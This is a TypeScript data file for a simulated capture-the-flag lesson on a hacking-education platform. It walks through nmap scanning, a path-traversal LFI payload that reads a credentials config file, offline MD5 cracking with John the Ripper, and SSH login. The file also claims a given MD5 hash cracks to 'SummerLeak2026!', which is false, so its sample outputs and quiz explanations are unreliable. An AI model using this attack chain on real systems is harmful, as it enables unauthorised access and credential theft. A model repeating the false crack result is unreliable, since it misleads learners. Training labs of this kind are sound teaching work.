import { ModuleItem, VirtualFileNode } from '../types/academy';

const MODULE_12_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'minibox2_playbook.txt': {
            name: 'minibox2_playbook.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: [
              '=================================================================',
              'PLAYABLE CTF MINI-BOX #2: "THE LEAKY WEB APP" (10.10.130.80)',
              '=================================================================',
              'Step 1 (Scan Doors):',
              '  nmap 10.10.130.80',
              '',
              'Step 2 (Inspect Web App & Exploit Vulnerable ?file= Parameter):',
              '  curl http://10.10.130.80',
              '  curl "http://10.10.130.80/view?file=../../var/www/config.bak"',
              '',
              'Step 3 (Crack the Leaked MD5 Hash & Gain Foothold for user.txt):',
              '  john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt',
              '  ssh devadmin@10.10.130.80',
              '================================================================='
            ].join('\n')
          },
          'leaked_hash.txt': {
            name: 'leaked_hash.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: 'devadmin:e99a18c428cb38d5f260853678922e03'
          },
          'rockyou.txt': {
            name: 'rockyou.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: '123456\npassword\nSummerLeak2026!\nadmin123'
          }
        }
      }
    }
  }
};

export const STAGE4_MODULE_12: ModuleItem = {
  id: 'mod-12',
  stageId: 'stage-4',
  number: 12,
  title: 'Module 12: Playable Mini-Box #2 ("The Leaky Web App")',
  summary:
    'Combine Nmap, LFI parameter exploitation (?file=), config hash extraction, offline John the Ripper cracking, and SSH login to capture your second CTF Mini-Box foothold!',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-12-1',
      moduleId: 'mod-12',
      number: '12.1',
      title: 'Playable CTF Mini-Box #2: "The Leaky Web App" (Full Foothold Walkthrough)',
      subtitle:
        'Put all of Stage 3 and Stage 4 together: Scan the box -> Find the vulnerable web parameter -> Read the leaked config hash -> Crack the hash -> Log into SSH and capture user.txt!',
      estimatedMinutes: 25,
      xp: 450,
      analogy: {
        objectTitle:
          'The 4-Domino CTF Foothold Chain: Knock (Nmap) -> Peek (LFI Config) -> Blend (Crack Hash) -> Walk In (SSH)',
        simpleStory:
          'Beginners often wonder: *"How do real TryHackMe and Hack The Box players go from just an IP address all the way to a logged-in Linux terminal?"* Think of it like knocking down **4 dominoes in a row**:\n1. **Domino 1 (Nmap):** You knock on `10.10.130.80` and discover Door 22 (SSH) and Door 80 (HTTP Web App) are open.\n2. **Domino 2 (Vulnerable Parameter):** You inspect the website on Door 80 and spot a file viewer URL (`/view?file=welcome.txt`). You replace `welcome.txt` with `../../var/www/config.bak` (LFI) to trick the web server into spilling its hidden configuration file!\n3. **Domino 3 (Crack the Hash):** Inside `config.bak`, you find the username `devadmin` and a 32-character MD5 password hash (`e99a18c428cb38d5f260853678922e03`). You run `john` with `rockyou.txt` and crack the hash in 1 second (`SummerLeak2026!`).\n4. **Domino 4 (Foothold & user.txt):** You take that cracked password over to Door 22 (`ssh devadmin@10.10.130.80`), walk straight into the server, and capture `user.txt`!',
        technicalStory:
          'This capstone Stage 4 scenario models a multi-stage initial access (foothold) kill chain: (1) TCP service discovery via `nmap` identifying OpenSSH (`22/tcp`) and a custom web application (`80/tcp`); (2) exploitation of an unvalidated file inclusion parameter (`/view?file=`) via relative path traversal (`../`) to exfiltrate `/var/www/config.bak`; (3) offline dictionary cracking of an extracted 128-bit MD5 credential digest (`e99a18c428cb38d5f260853678922e03`) using `john` and `rockyou.txt`; and (4) credential reuse against `sshd` on TCP/22 to achieve an authenticated shell and retrieve `/home/devadmin/user.txt`.',
        mappings: [
          {
            realWorld: 'Domino 1: Checking Which Building Doors Are Unlocked',
            cyberTerm: 'nmap 10.10.130.80',
            plainMeaning:
              'Reveals that Port 22 (SSH) and Port 80 (HTTP Web App) are open on our Mini-Box target.'
          },
          {
            realWorld: 'Domino 2: Tricking the File Viewer into Opening the Secret Config',
            cyberTerm: '/view?file=../../var/www/config.bak',
            plainMeaning:
              'An LFI (Local File Inclusion) bug where `?file=` lets us step out of the public folder and read the server’s backup config.'
          },
          {
            realWorld: 'Domino 3: Turning the 32-Character Smoothie Back into a Password',
            cyberTerm: 'john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt',
            plainMeaning:
              'Cracks the MD5 hash (`e99a18c428cb38d5f260853678922e03`) found inside `config.bak` to reveal the real password (`SummerLeak2026!`).'
          },
          {
            realWorld: 'Domino 4: Unlocking the Armored Staff Door with the Cracked Key',
            cyberTerm: 'ssh devadmin@10.10.130.80',
            plainMeaning:
              'Logs into Port 22 as `devadmin` and reads `/home/devadmin/user.txt` to win the Mini-Box!'
          }
        ]
      },
      cyberLinuxBridge: {
        title: 'Why Web App Config Files Are the #1 Bridge to Linux SSH Access',
        whyItMattersSimple:
          'When a web application runs on Linux, it needs to store its database passwords and admin hashes somewhere on the Linux hard drive—usually in files named `config.php`, `.env`, `settings.py`, or `config.bak` inside `/var/www/`. Because humans almost always reuse passwords across accounts, cracking a password hash found in a `/var/www/` web config file very often gives you the exact password for a real Linux user account in `/home/` over SSH (Port 22)!',
        whyItMattersTechnical:
          'Web applications frequently store credential artifacts in `/var/www/` configuration files readable by the `www-data` UID. Exploiting LFI (`?file=`) allows an unauthenticated remote attacker to read any file permitted to `www-data`, extract password hashes, crack them offline, and pivot from a restricted web context (`uid=33`) to an interactive shell user (`uid=1000`) via SSH.',
        topTargets: [
          {
            artifact: 'Step 1: Port Discovery',
            locationExample: 'nmap 10.10.130.80',
            hackerUse:
              'Confirm Port 80 (Web) and Port 22 (SSH) are open together—the classic "Find credentials on Web -> Log into SSH" setup!',
            defenderFix:
              'Restrict SSH access to trusted management IPs or VPN subnets via firewall rules (`ufw allow from 10.10.0.0/16 to any port 22`).'
          },
          {
            artifact: 'Step 2: Vulnerable File Parameter',
            locationExample: 'curl "http://10.10.130.80/view?file=../../var/www/config.bak"',
            hackerUse:
              'Test `?file=` with `../` traversal to read `/var/www/config.bak` and extract the `devadmin` MD5 hash.',
            defenderFix:
              'Sanitize file parameters with `basename()` and store sensitive config files outside the web root with `0600` permissions.'
          },
          {
            artifact: 'Step 3: Offline Hash Cracking',
            locationExample: 'john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt',
            hackerUse:
              'Feed the 32-char MD5 hash (`e99a18c428cb38d5f260853678922e03`) into John the Ripper to recover `SummerLeak2026!`.',
            defenderFix:
              'Never use fast, unsalted MD5 for passwords; use `bcrypt` (`$2y$`) or `Argon2id` with a high work factor.'
          },
          {
            artifact: 'Step 4: SSH Foothold & user.txt',
            locationExample: 'ssh devadmin@10.10.130.80',
            hackerUse:
              'Authenticate to Port 22 with `devadmin : SummerLeak2026!` and read `/home/devadmin/user.txt`!',
            defenderFix:
              'Enforce SSH key-only authentication and prohibit password reuse between web databases and OS user accounts.'
          }
        ]
      },
      visualModel: {
        title: 'Mini-Box #2 ("The Leaky Web App") 4-Step Kill Chain Walkthrough',
        type: 'http-inspector',
        subtitleSimple:
          'Click through the 4 steps below before jumping into the terminal—every command you need to conquer `10.10.130.80` is mapped out here.',
        subtitleTechnical:
          'Step-by-step trace of the `10.10.130.80` exploitation chain from Nmap recon to LFI hash extraction, offline cracking, and SSH foothold.',
        steps: [
          {
            id: 'mb2-step-1',
            label: 'Step 1: Scan Target 10.10.130.80 with Nmap',
            actor: 'Nmap Recon',
            simpleDesc:
              'Start by scanning `10.10.130.80`. You see Port 22 (SSH) and Port 80 (HTTP) open. Following our Golden Rule from Module 9, we leave Port 22 alone for now and inspect Port 80 first!',
            technicalDesc:
              'Initial TCP scan of `10.10.130.80` identifies `22/tcp (ssh)` and `80/tcp (http)`.',
            packetOrCommandPreview:
              '$ nmap 10.10.130.80\nPORT   STATE SERVICE VERSION\n22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu\n80/tcp open  http    Apache httpd 2.4.52 (LeakyDocs Portal)'
          },
          {
            id: 'mb2-step-2',
            label: 'Step 2: Inspect the Web App & Exploit the Vulnerable `?file=` Parameter',
            actor: 'Curl + LFI Exploit',
            simpleDesc:
              'Running `curl http://10.10.130.80` shows a document link `/view?file=welcome.txt` and a developer comment mentioning `/var/www/config.bak`. We test LFI by running `curl "http://10.10.130.80/view?file=../../var/www/config.bak"`!',
            technicalDesc:
              'Inspecting `/` reveals the `/view?file=` endpoint. Passing `../../var/www/config.bak` traverses out of `/var/www/html/docs/` and reads `/var/www/config.bak`.',
            packetOrCommandPreview:
              '$ curl "http://10.10.130.80/view?file=../../var/www/config.bak"\n# LEAKYDOCS BACKEND CONFIGURATION BACKUP\nDB_HOST=localhost\nADMIN_USER=devadmin\nADMIN_PASS_MD5=e99a18c428cb38d5f260853678922e03'
          },
          {
            id: 'mb2-step-3',
            label: 'Step 3: Crack the Leaked 32-Character MD5 Hash with John the Ripper',
            actor: 'John + rockyou.txt',
            simpleDesc:
              'Look at `e99a18c428cb38d5f260853678922e03`—it is 32 hex characters long, which means MD5! We saved it in `leaked_hash.txt` for you. Run `john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt` to crack it!',
            technicalDesc:
              'Running John the Ripper with `--format=raw-md5` and `--wordlist=rockyou.txt` against `leaked_hash.txt` recovers the plaintext password `SummerLeak2026!`.',
            packetOrCommandPreview:
              '$ john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt\nLoaded 1 password hash (Raw-MD5)\nSummerLeak2026!      (devadmin)\nSession completed.'
          },
          {
            id: 'mb2-step-4',
            label: 'Step 4: Log Into SSH as `devadmin` and Capture `user.txt`!',
            actor: 'SSH Foothold (TCP/22)',
            simpleDesc:
              'Now that we know `devadmin`’s password is `SummerLeak2026!`, we walk straight through Door 22 by typing `ssh devadmin@10.10.130.80`, which logs us in and prints `user.txt`!',
            technicalDesc:
              'Authenticating to `devadmin@10.10.130.80` over SSH establishes an interactive user foothold and reveals `/home/devadmin/user.txt`.',
            packetOrCommandPreview:
              '$ ssh devadmin@10.10.130.80\nWelcome to Ubuntu 22.04.4 LTS (LeakyWeb Server - 10.10.130.80)\ndevadmin@leaky-webapp:~$ cat /home/devadmin/user.txt\nflag{leaky_webapp_foothold_captured_12}'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Step 1 & 2a: Scan the Box & Inspect the Front Page HTML',
          fullCommand: 'nmap 10.10.130.80 && curl http://10.10.130.80',
          summarySimple:
            'Scans 10.10.130.80 to see open ports (22 and 80), then fetches the website front page to spot the vulnerable `/view?file=` parameter.',
          summaryTechnical:
            'Chains TCP port enumeration (`nmap`) with HTTP root document inspection (`curl`).',
          sampleOutput:
            '22/tcp open ssh\n80/tcp open http\n---\n<h1>LeakyDocs Document Viewer</h1>\n<p>Read welcome note: /view?file=welcome.txt</p>\n<!-- Dev Note: Old config backup saved at /var/www/config.bak -->',
          tokens: [
            {
              part: 'nmap 10.10.130.80',
              role: 'command',
              simpleMeaning: 'Knocks on the target’s doors to reveal Port 22 (SSH) and Port 80 (HTTP).',
              technicalMeaning: 'Runs Nmap port discovery against `10.10.130.80`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Immediately runs the next command once Nmap finishes.',
              technicalMeaning: 'Logical AND command chaining operator.'
            },
            {
              part: 'curl http://10.10.130.80',
              role: 'command',
              simpleMeaning: 'Prints the HTML source code of the website on Port 80 so we can spot URL parameters and developer comments.',
              technicalMeaning: 'Fetches the HTTP response body from `http://10.10.130.80/`.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Step 2b: Exploit the LFI Parameter (`?file=`) to Read `/var/www/config.bak`',
          fullCommand: 'curl "http://10.10.130.80/view?file=../../var/www/config.bak"',
          summarySimple:
            'Uses `../` directory traversal inside the `?file=` URL parameter to read the hidden backup config file and steal `devadmin`’s MD5 password hash.',
          summaryTechnical:
            'Exploits Local File Inclusion on `/view?file=` via relative path traversal to dump `/var/www/config.bak`.',
          sampleOutput:
            '# LEAKYDOCS BACKEND CONFIGURATION BACKUP\nADMIN_USER=devadmin\nADMIN_PASS_MD5=e99a18c428cb38d5f260853678922e03',
          tokens: [
            {
              part: 'curl',
              role: 'command',
              simpleMeaning: 'Sends our crafted HTTP request from the terminal.',
              technicalMeaning: 'HTTP client invocation.'
            },
            {
              part: '"http://10.10.130.80/view?file=../../var/www/config.bak"',
              role: 'argument',
              simpleMeaning:
                'Replaces `welcome.txt` with `../../var/www/config.bak` so the server climbs out of its docs folder and prints the secret config file!',
              technicalMeaning: 'LFI traversal payload targeting `/var/www/config.bak`.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Step 3 & 4: Crack the Hash with John & Log Into SSH to Capture `user.txt`',
          fullCommand: 'john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt && ssh devadmin@10.10.130.80',
          summarySimple:
            'Cracks the 32-character MD5 hash (`e99a18c428cb38d5f260853678922e03` -> `SummerLeak2026!`) and immediately logs into SSH as `devadmin` to capture `user.txt`!',
          summaryTechnical:
            'Executes an offline MD5 dictionary crack via John the Ripper and chains authenticated SSH login to `devadmin@10.10.130.80`.',
          sampleOutput:
            'Loaded 1 password hash (Raw-MD5)\nSummerLeak2026!      (devadmin)\n---\nAuthenticating to devadmin@10.10.130.80 on Port 22...\ndevadmin@leaky-webapp:~$ cat /home/devadmin/user.txt\nflag{leaky_webapp_foothold_captured_12}',
          tokens: [
            {
              part: 'john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt',
              role: 'command',
              simpleMeaning:
                'Uses John the Ripper and `rockyou.txt` to crack the MD5 hash saved in `leaked_hash.txt`.',
              technicalMeaning: 'Runs John dictionary attack against `leaked_hash.txt`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Runs the SSH login command right after John finishes cracking the password.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'ssh devadmin@10.10.130.80',
              role: 'command',
              simpleMeaning:
                'Logs into Door 22 (SSH) on `10.10.130.80` as user `devadmin` using the newly cracked password and prints `user.txt`!',
              technicalMeaning: 'Initiates SSH session as `devadmin` on `10.10.130.80`.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'TryHackMe: LFI Basics / Inclusion / Corridor & Mini-Box #2',
        platform: 'TryHackMe',
        scenarioSimple:
          'You just learned the exact 4-step rhythm that solves dozens of TryHackMe and Hack The Box machines (like *Inclusion* and *Simple CTF*): Scan with Nmap -> Find a web flaw (like `?file=` LFI) -> Pull out a config file with a password or hash -> Crack it and log into SSH for `user.txt`!',
        scenarioTechnical:
          'Chaining web information disclosure (LFI/SQLi) with offline hash cracking (`john`/`hashcat`) and SSH credential reuse is the standard CTF foothold pattern.',
        clueToLookFor:
          'Whenever you find a config file via LFI (`config.bak`, `.env`, `wp-config.php`), immediately look for lines like `PASS=`, `HASH=`, or 32/64-character hex strings!',
        numberOneMistake:
          'Finding a password hash inside a web config file and forgetting to test that cracked password on Port 22 (SSH) with the username listed in the config or in `/etc/passwd`!',
        proTip:
          'In our terminal lab below, you can either run each step one by one (`nmap` -> `curl` -> `john` -> `ssh`) or click the starter commands to see the full attack chain in action!'
      },
      lab: {
        id: 'lab-12-1',
        title: 'Playable CTF Mini-Box #2: "The Leaky Web App" (Target: 10.10.130.80)',
        scenarioSimple:
          'Conquer your second CTF Mini-Box! Target IP is `10.10.130.80`. Step 1: Run `nmap 10.10.130.80` to discover open ports. Step 2: Inspect the web app (`curl http://10.10.130.80`) and exploit the vulnerable `?file=` parameter using `curl "http://10.10.130.80/view?file=../../var/www/config.bak"` to read the leaked config file and MD5 hash. Step 3: Crack the hash with `john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt`, then log in via `ssh devadmin@10.10.130.80` to capture `user.txt`!',
        scenarioTechnical:
          'Complete the 4-stage foothold kill chain against `10.10.130.80`: enumerate services with `nmap`, exploit LFI on `/view?file=../../var/www/config.bak` to extract `devadmin`’s MD5 digest, crack `leaked_hash.txt` using `john`, and authenticate via `ssh devadmin@10.10.130.80` to capture `user.txt`.',
        targetIp: '10.10.130.80',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-attackbox',
        flagValue: 'flag{leaky_webapp_foothold_captured_12}',
        xpReward: 450,
        objectives: [
          {
            id: 'obj-12-1',
            label: 'Step 1: Run `nmap 10.10.130.80` & inspect the web app (`curl http://10.10.130.80`)',
            checkCommandOrOutput: 'nmap'
          },
          {
            id: 'obj-12-2',
            label: 'Step 2: Read `/var/www/config.bak` via `?file=` LFI & crack the MD5 hash with `john`',
            checkCommandOrOutput: 'config.bak|e99a18c428cb38d5f260853678922e03|john'
          },
          {
            id: 'obj-12-3',
            label: 'Step 3: Log into SSH (`ssh devadmin@10.10.130.80`) and submit the `user.txt` flag',
            checkCommandOrOutput: 'flag{leaky_webapp_foothold_captured_12}'
          }
        ],
        hints: [
          'Hint 1: Start by scanning the box and checking the website front page: run `nmap 10.10.130.80` and then `curl http://10.10.130.80`. Notice the `/view?file=` parameter and the comment about `/var/www/config.bak`!',
          'Hint 2: Exploit the vulnerable `?file=` parameter to read the backup config file: `curl "http://10.10.130.80/view?file=../../var/www/config.bak"`. Then crack the leaked MD5 hash with: `john --format=raw-md5 --wordlist=rockyou.txt leaked_hash.txt`',
          'Reveal Step: Now that John cracked `devadmin`’s password (`SummerLeak2026!`), log into SSH to grab the flag: type `ssh devadmin@10.10.130.80` and submit `flag{leaky_webapp_foothold_captured_12}`!'
        ],
        filesystem: MODULE_12_FILESYSTEM,
        simulatedNetwork: {
          ports: [
            {
              port: 22,
              protocol: 'tcp',
              state: 'open',
              service: 'ssh',
              version: 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.6',
              beginnerNote: 'Door 22: SSH Remote Terminal (Log in as devadmin after cracking config hash!)'
            },
            {
              port: 80,
              protocol: 'tcp',
              state: 'open',
              service: 'http',
              version: 'Apache httpd 2.4.52 ((Ubuntu) - LeakyDocs Web App)',
              beginnerNote: 'Door 80: HTTP Web Server (Contains vulnerable /view?file= parameter)'
            }
          ],
          httpRoutes: {
            '/': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)',
                'Content-Type': 'text/html; charset=UTF-8'
              },
              body: [
                '<!DOCTYPE html>',
                '<html>',
                '  <head><title>LeakyDocs Portal (10.10.130.80)</title></head>',
                '  <body>',
                '    <h1>LeakyDocs Internal Document Reader</h1>',
                '    <p>View public announcement: <a href="/view?file=welcome.txt">/view?file=welcome.txt</a></p>',
                '    <!-- TODO (devadmin): Move /var/www/config.bak out of the server before audit! -->',
                '  </body>',
                '</html>'
              ].join('\n')
            },
            '/view?file=welcome.txt': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: 'Welcome to LeakyDocs! Tip: Try replacing welcome.txt with ../../var/www/config.bak'
            },
            '/view?file=config.bak': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: [
                '# ===============================================================',
                '# LEAKYDOCS BACKEND CONFIGURATION BACKUP (/var/www/config.bak)',
                '# ===============================================================',
                'APP_ENV=staging',
                'ADMIN_USERNAME=devadmin',
                'ADMIN_PASSWORD_HASH_MD5=e99a18c428cb38d5f260853678922e03',
                '# (Hash saved locally to leaked_hash.txt! Crack it with john and log in via ssh devadmin@10.10.130.80)'
              ].join('\n')
            },
            '/view?file=../../var/www/config.bak': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: [
                '# ===============================================================',
                '# LEAKYDOCS BACKEND CONFIGURATION BACKUP (/var/www/config.bak)',
                '# ===============================================================',
                'APP_ENV=staging',
                'ADMIN_USERNAME=devadmin',
                'ADMIN_PASSWORD_HASH_MD5=e99a18c428cb38d5f260853678922e03',
                '# (Hash saved locally to leaked_hash.txt! Crack it with john and log in via ssh devadmin@10.10.130.80)'
              ].join('\n')
            }
          }
        }
      },
      quizQuestion: {
        question:
          'In Mini-Box #2 ("The Leaky Web App"), how did exploiting the web parameter `/view?file=../../var/www/config.bak` allow us to log into Port 22 (SSH)?',
        options: [
          'It automatically turned off the SSH password requirement',
          'It let us read the backend config file containing `devadmin`’s MD5 password hash, which we cracked offline with John the Ripper and reused to log into SSH!',
          'It changed the server’s IP address',
          'It converted Port 80 into Port 22'
        ],
        correctIndex: 1,
        explanation:
          'Nailed it! That 4-step chain (Nmap -> Web LFI Config Leak -> Crack Hash with John -> SSH Login) is one of the most essential skills for solving real TryHackMe and Hack The Box rooms!'
      },
      quizQuestions: [
        {
          question:
            'Question 1 of 4: When you inspected `http://10.10.130.80`, what clue told you that the website might be vulnerable to Local File Inclusion (LFI)?',
          options: [
            'The URL parameter `/view?file=welcome.txt` loads a filename directly from the server, plus an HTML comment mentioned `/var/www/config.bak`',
            'The page used an `<h1>` heading tag',
            'The server was running on IP address `10.10.130.80`',
            'Port 22 was open'
          ],
          correctIndex: 0,
          explanation:
            'Spot on! Parameters like `?file=`, `?page=`, or `?doc=` that take a filename are prime candidates for `../` path traversal.'
        },
        {
          question:
            'Question 2 of 4: Inside `/var/www/config.bak`, you found `ADMIN_PASSWORD_HASH_MD5=e99a18c428cb38d5f260853678922e03`. Even if the label didn’t say `MD5`, how could you tell it was an MD5 hash?',
          options: [
            'Because it starts with `$6$`',
            'Because it is exactly 32 hexadecimal characters (`0-9`, `a-f`) long',
            'Because it contains exclamation marks',
            'Because it is 64 characters long'
          ],
          correctIndex: 1,
          explanation:
            'Correct! A 32-character hexadecimal string is the signature fingerprint of an MD5 hash (whereas 64 hex characters is SHA-256).'
        },
        {
          question:
            'Question 3 of 4: Why did we crack `e99a18c428cb38d5f260853678922e03` offline on our AttackBox with `john` instead of typing the hash directly into the SSH password prompt?',
          options: [
            'Because SSH requires the original plaintext password (`SummerLeak2026!`), not the one-way MD5 smoothie hash stored in the database/config',
            'Because SSH cannot type numbers',
            'Because `john` is an SSH client',
            'Because Port 22 only accepts 64-character passwords'
          ],
          correctIndex: 0,
          explanation:
            'Exactly! A password hash is a one-way fingerprint stored by the server. To log in through the front door (SSH), you must crack the hash back into the real plaintext password (`SummerLeak2026!`) first.'
        },
        {
          question:
            'Question 4 of 4: Once you log into a target server via `ssh devadmin@10.10.130.80` as a regular user, what have you achieved in CTF terminology?',
          options: [
            'A "Foothold" (Initial Shell Access as a standard user, allowing you to capture `user.txt`)',
            'A "Firewall Reset"',
            'A "DNS Lookup"',
            'An "ARP Broadcast"'
          ],
          correctIndex: 0,
          explanation:
            'Congratulations! Gaining your first logged-in shell on the target machine and capturing `user.txt` is called getting your **Foothold**—and in Stage 5, you will learn how to escalate from this foothold all the way to `root`!'
        }
      ]
    }
  ]
};
